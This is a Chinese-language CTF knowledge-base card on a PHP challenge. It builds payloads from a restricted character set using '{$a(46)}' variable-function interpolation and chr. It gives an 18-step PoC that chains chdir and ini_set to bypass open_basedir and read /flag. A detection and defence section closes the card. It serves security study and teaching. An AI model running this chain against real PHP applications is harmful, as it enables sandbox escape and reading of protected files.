---
id: ctf-web-php-double-quote-variable-function-interpolation-open-basedir
title: PHP 双引号字符串 {$var(args)} 可变函数插值构造受限字符集 payload：targeting 只许 $(){} 字母数字时用 chr 拼出 . / 与函数名链，launch 的 eval 执行 chdir+ini_set 绕 open_basedir
type: scenario
domain: ctf
path: ctf/web
technique: php-double-quote-variable-function-interpolation-restricted-chars-payload
tags:
- ctf
- web
- php
- variable-variable
- string-interpolation
- restricted-charset
- eval
- open-basedir
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1286
  verified_at: '2026-12-15T05:07:15+08:00'
  notes: 已对照原文与图01-07核对：targeting 两字段字符白名单、{$a(46)} 可变函数插值、a~r 共 18 条 targeting 链、launch eval 后由 $p 读出 flag 均与原文一致；已按原图 07 输出将 $l/$n 变量值更正为 /app:/sandbox 与 ..。未本机复跑。
url: /docs/ctf/web/ctf-web-php-double-quote-variable-function-interpolation-open-basedir/
draft: false
kb_aliases:
- '{$a(46)} 双引号插值调用可变函数'
- PHP 可变变量插值构造 payload
- 受限字符集 targeting payload
- launch eval open_basedir bypass
- chdir ini_set 读 /flag
- PHP 字符串插值 可变函数
---

## 一句话结论

一个 PHP 沙盒 shell 的 `targeting [code] [position]` 把位置串存成变量（code 限 `a-zA-Z0-9`，position 限 `a-zA-Z0-9})$({_+-,.` 且限长），`launch` 时 `eval` 执行这些变量；由于 PHP 双引号字符串里的 `{$a(46)}` 会按「可变函数插值」调用变量函数 `$a`，可以先用 `a=chr` 建 `b={$a(46)}` 得 `.`、`c={$b}{$b}` 得 `..`、`d={$a(47)}` 得 `/`，再逐条拼出 `file_get_contents`、`chdir('js')`、`ini_set('open_basedir','..')`、`chdir('..')`、`ini_set('open_basedir','/')` 链，最终 `printf(file_get_contents('/flag'))` 绕过 open_basedir 读出 flag。

## 原理

- **受限入口**：`targeting code position` 的 `code` 只允许 `a-zA-Z0-9`，`position` 只允许 `a-zA-Z0-9})$({_+-,.`（fuzz 得到），且有长度限制；命令执行发生在 `launch`（隐藏命令提示“launch 时会调用 eval”），把此前设置的变量拿去做字符串插值/执行。
- **`{$var(args)}` 是合法插值**：PHP 双引号字符串的复杂（curly）语法允许 `{$变量函数(参数)}`——解析为 `T_CURLY_OPEN` + `callable_variable → function_call`，运行时调用 `$a(46)` 并把返回值插进字符串。于是 position 里的 `{$a(46)}` 在被求值时变成 `chr(46)` = `.`。
- **单字符变量当积木**：已存好的单字符变量可继续当函数名/字符串片段：`{$i}contents` 把 `file_get_` 拼成 `file_get_contents`；`{$b}{$b}` 把 `.` 拼成 `..`；`{$g($e)}` 调 `$g`=`chdir` 传 `$e`=`js`。原文的 18 步 chain（code→position）：
  - `a=chr`，`b={$a(46)}`（`.`），`c={$b}{$b}`（`..`），`d={$a(47)}`（`/`）
  - `e=js`，`f=open_basedir`，`g=chdir`，`h=ini_set`，`i=file_get_`，`j={$i}contents`
  - `k={$g($e)}`（chdir('js')），`l={$h($f,$c)}`（ini_set('open_basedir','..')），`m={$g($c)}`（chdir('..')），`n={$h($f,$d)}`（ini_set('open_basedir','/')）
  - `o={$d}flag`（`/flag`），`p={$j($o)}`（file_get_contents('/flag')），`q=printf`，`r={$q($p)}`
- **open_basedir 绕过**：借用经典 `chdir('子目录')→ini_set('open_basedir','..')→chdir('..')→ini_set('open_basedir','/')` 窄化检查相对路径的缺陷（见关联卡），把允许范围放大到 `/` 后读 `/flag`。
- **为什么能成**：唯一被限制的是输入字符集；`chr()` 与字符串插值的函数调用把「字面量」变成「运行期算出来的字符串」，受限字符集拼接即失效。

## 触发条件

- PHP 应用提供把字符/字符串片段写入变量、随后 `eval`/插值执行这些变量的功能（沙盒 shell、模板、规则引擎等）。
- 白名单允许 `$ { } ( )` 与字母数字（能写 `{$a(46)}`、`chr`、`chdir`、`ini_set`）。
- 目标存在 open_basedir 限制（或有其他需要拼接的长字符串/函数名）。

## 利用步骤

1. 找可写变量的命令（原文 `targeting [code] [position]`），fuzz 出两字段的字符白名单。
2. 先 `a=chr`，`b={$a(46)}` 这类短构造，确认 `{$a(46)}` 被插值成 `.`。
3. 按链路逐条设置：拼 `..` `/`、函数名（`file_get_`+`contents`）、函数调用 `{$g($e)}`。
4. 触发 `launch`（eval），读回响应里的 flag。
5. 按目标 open_basedir 结构微调 chdir/ini_set 步数。

## PoC

原文 targeting 序列（按原文照录）：

```python
targeting('a','chr')
targeting('b','{$a(46)}')
targeting('c','{$b}{$b}')
targeting('d','{$a(47)}')
targeting('e','js')
targeting('f','open_basedir')
targeting('g','chdir')
targeting('h','ini_set')
targeting('i','file_get_')
targeting('j','{$i}contents')
targeting('k','{$g($e)}')
targeting('l','{$h($f,$c)}')
targeting('m','{$g($c)}')
targeting('n','{$h($f,$d)}')
targeting('o','{$d}flag')
targeting('p','{$j($o)}')
targeting('q','printf')
targeting('r','{$q($p)}')
```

对应变量值（原文输出）：`$b = "."`、`$j = "file_get_contents"`、`$k = 1`、`$l = "/app:/sandbox"`、`$m = 1`、`$n = ".."`、`$o = "/flag"`、`$p = "flag{...}"`、`$r = "47"` 等。

## 变体与关联

- **前置链**：同一题 `login` 处 SQL 注入（空格换 `/**/` 的盲注）+ 前端泄露的 TOTP 见 [[web-generic-sqli-space-delimited-command-parser-comment-space-totp]]。
- **open_basedir 机制**：[[web-php-open-basedir-bypass-classic-methods]]（chdir+ini_set 窄化检查缺陷）。
- **同类插值技巧**：[[web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection]]、[[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]。
- **边界**：position 白名单不含 `{`/`$` 时插值不可用；eval 被禁或 open_basedir 已禁止 ini_set 时失效。

## 检测与防御

- 不要用 eval 执行用户可写变量；需要沙盒时用白名单值（enum）而非字符串拼接。
- 禁止对用户可控内容做双引号插值/可变变量/可变函数；`disable_functions` 禁 `ini_set`/`chdir` 等。
- 检测：输入出现 `{$`、`chr(`、`ini_set`、`chdir`、`open_basedir` 等特征；异常的多条 targeting 序列。
